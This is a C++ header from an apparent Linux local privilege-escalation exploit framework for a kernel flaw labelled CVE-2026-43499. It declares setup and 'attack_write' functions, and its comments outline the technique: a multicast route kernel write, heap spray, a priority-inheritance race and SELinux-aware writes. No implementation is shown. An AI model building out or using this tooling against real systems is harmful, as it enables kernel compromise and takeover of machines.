#ifndef LSPRIVILEGE_CVE2026_43499_BACKEND_HPP
#define LSPRIVILEGE_CVE2026_43499_BACKEND_HPP

#include "memory/payload_builder.h"
#include "profile/model.h"
#include "session/exploit_session.hpp"
#include "session/stage_types.hpp"
#include "support/status.hpp"

namespace lsprivilege::session::backend {
    struct Cve2026_43499Policy final {
        /* setup + one multicast kernel write selected by RuntimeConfig::write:
         *   leaf=true  -> pure 8-byte zero write
         *   leaf=false -> page-derived preserve-child write (selinux layout) */
        [[nodiscard]] static StageResult run_write(
                ExploitSession &session,
                const profile::kernel_offsets &decoded);

        /* One multicast route write: heap spray + PI race. */
        [[nodiscard]] static Status attack_write(
                ExploitSession &session,
                const memory::WriteRequest &request);

        [[nodiscard]] static StageResult run_setup(
                ExploitSession &session,
                const profile::kernel_offsets &decoded);
    };
}

#endif
